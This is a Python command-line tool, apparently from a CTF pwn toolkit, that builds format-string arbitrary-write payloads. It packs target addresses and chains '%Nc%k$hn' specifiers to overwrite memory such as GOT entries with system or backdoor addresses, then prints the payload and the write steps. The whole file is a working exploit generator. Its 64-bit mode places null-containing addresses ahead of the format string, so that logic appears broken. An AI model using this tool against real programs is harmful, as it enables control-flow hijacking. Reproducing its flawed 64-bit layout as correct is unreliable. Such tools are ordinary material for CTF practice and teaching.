#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""fmt_write_template.py — 格式化字符串任意写（%hn）模板生成器（CTFkit · Pwn 扩展原创）

给定：要写的地址 --addr、要写的值 --value（比如某 GOT 项改成 system/后门地址）、
      「放地址的缓冲区」在 printf 参数里是第几个 --offset（用 fmt_offset 找）。
输出：payload = 若干地址（小端） + 格式化串（%<宽度>c%<位置>$hn 逐个写 2 字节）；含 payload 的 hex 形式与步骤说明。

  --bits 64（默认）：地址按 8 字节打包，每个地址占 1 个 printf 参数槽（x86-64 每个参数槽 8 字节）
  --bits 32        ：地址按 4 字节打包

用法示例：
    python scripts/pwn/fmt_write_template.py --addr 0x404018 --value 0x401186 --offset 6 --bits 64
"""
import argparse
import json
import struct
import sys


def num(s: str) -> int:
    s = (s or "").strip()
    return int(s, 16) if s.lower().startswith("0x") else int(s)


def build(addr: int, value: int, offset: int, bits: int):
    if bits == 64:
        pack = struct.pack
        size = 8
        n = 4 if value >= (1 << 32) else (2 if value >= (1 << 16) else 1)
    else:
        size = 4
        n = 2 if value >= (1 << 16) else 1
    chunks = [(addr + 2 * i, (value >> (16 * i)) & 0xFFFF) for i in range(n)]
    addrs = b"".join(struct.pack("<Q" if bits == 64 else "<I", a) for a, _ in chunks)
    printed = len(addrs)
    fmt_parts = []
    steps = []
    for i, (a, v) in enumerate(chunks):
        pos = offset + i
        need = (v - printed) % 65536
        if need == 0:
            steps.append({"addr": hex(a), "value16": v, "pos": pos, "width": 0, "note": "已恰好相等，跳过"})
            continue
        fmt_parts.append("%{}c%{}$hn".format(need, pos))
        steps.append({"addr": hex(a), "value16": v, "pos": pos, "width": need})
        printed = (printed + need) % (1 << 32)
    fmt = "".join(fmt_parts)
    return addrs, fmt, steps


def main():
    ap = argparse.ArgumentParser(description="格式化字符串任意写模板：地址串 + %<宽度>c%<位置>$hn 逐个写 2 字节",
                                 epilog="示例: fmt_write_template.py --addr 0x404018 --value 0x401186 --offset 6")
    ap.add_argument("--addr", required=True, help="目标地址（要写到哪，如 GOT 项地址）")
    ap.add_argument("--value", required=True, help="要写入的值（如 system/win 地址）")
    ap.add_argument("--offset", type=int, required=True, help="缓冲区起始在 printf 参数中的下标（1 起）")
    ap.add_argument("--bits", choices=["64", "32"], default="64")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    try:
        addr, value = num(a.addr), num(a.value)
    except Exception as e:
        print(json.dumps({"ok": False, "error": str(e)}, ensure_ascii=False) if a.json else "[!] 解析数字失败: %s" % e)
        return 2
    bits = int(a.bits)
    if bits == 64 and not (0 <= addr < (1 << 64) and 0 <= value < (1 << 64)):
        msg = "64 位模式下地址/值超出 64 位"
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return 2
    if bits == 32 and not (0 <= addr < (1 << 32) and 0 <= value < (1 << 32)):
        print(json.dumps({"ok": False, "error": "32 位模式下值超出 32 位（--value 太大，或改用 --bits 64）"}, ensure_ascii=False) if a.json else "[!] 32 位模式下值超出 32 位（--value 太大，或改用 --bits 64）")
        return 2
    addrs, fmt, steps = build(addr, value, a.offset, bits)
    payload = addrs + fmt.encode()
    lines = [
        "[目标] 往 0x%x 写 0x%x（%d 位）" % (addr, value, bits),
        "[地址串] %d 字节：%s（放在缓冲区最前面；64 位地址常有 \\x00，注意用 read/封装函数送入）" % (len(addrs), addrs.hex()),
        "[格式串] %s" % fmt,
        "[写步骤]"]
    for i, st in enumerate(steps):
        if st.get("width", 0) == 0:
            lines.append("  第 %d 步：%s 处已是 0x%04x → 跳过" % (i + 1, st["addr"], st["value16"]))
        else:
            lines.append("  第 %d 步：往 0x%x（第 %d 个参数）写 0x%04x：先用 %%(%d)c 打够字节数再 %%hn" % (i + 1, int(st["addr"], 16), st["pos"], st["value16"], st["width"]))
    lines.append("[payload] %d 字节，hex: %s" % (len(payload), payload.hex()))
    lines.append("[提示] --offset 用 fmt_offset 先找（如发 AAAAAAAA.%p.%p... 看第几个是 0x41414141…）；写完记得程序要继续跑到被改写的函数被调用。")
    out = {"ok": True, "addr": hex(addr), "value": hex(value), "bits": bits, "offset": a.offset,
           "addr_bytes_hex": addrs.hex(), "fmt": fmt, "steps": steps, "payload_hex": payload.hex()}
    print(json.dumps(out, ensure_ascii=False, indent=1) if a.json else "\n".join(lines))
    return 0


if __name__ == "__main__":
    sys.exit(main())